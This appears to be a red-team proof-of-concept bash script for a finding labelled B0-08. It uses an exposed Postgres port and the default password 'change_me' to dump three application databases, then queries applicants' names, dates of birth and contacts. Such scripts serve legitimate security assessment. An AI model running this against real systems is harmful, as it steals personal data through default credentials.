#!/usr/bin/env bash
# B0-08: the Postgres port is published and the default password is `change_me`.
# Dumps all three databases without touching the agent at all.
#
#   ./direct_db.sh            # all three databases
#   ./direct_db.sh mai_backend
set -euo pipefail
cd "$(dirname "$0")/../.."

DB="${1:-}"
USER_NAME="${POSTGRES_USER:-mai_agent}"
PASSWORD="${POSTGRES_PASSWORD:-change_me}"
OUT="redteam/kit/evidence"
mkdir -p "$OUT"

dump_one() {
  local name="$1"
  echo "[*] dumping $name"
  PGPASSWORD="$PASSWORD" pg_dump -h localhost -p 5432 -U "$USER_NAME" -d "$name" \
    --no-owner --no-privileges > "$OUT/${name}.sql"
  echo "    -> $OUT/${name}.sql ($(wc -c < "$OUT/${name}.sql") bytes)"
}

if [[ -n "$DB" ]]; then
  dump_one "$DB"
else
  dump_one mai_agent
  dump_one mai_fis_gia
  dump_one mai_backend
fi

echo "[*] quick peek at the agent's own DB"
PGPASSWORD="$PASSWORD" psql -h localhost -p 5432 -U "$USER_NAME" -d mai_agent -c \
  "SELECT full_name, date_of_birth, contact FROM applicants ORDER BY full_name LIMIT 20;"
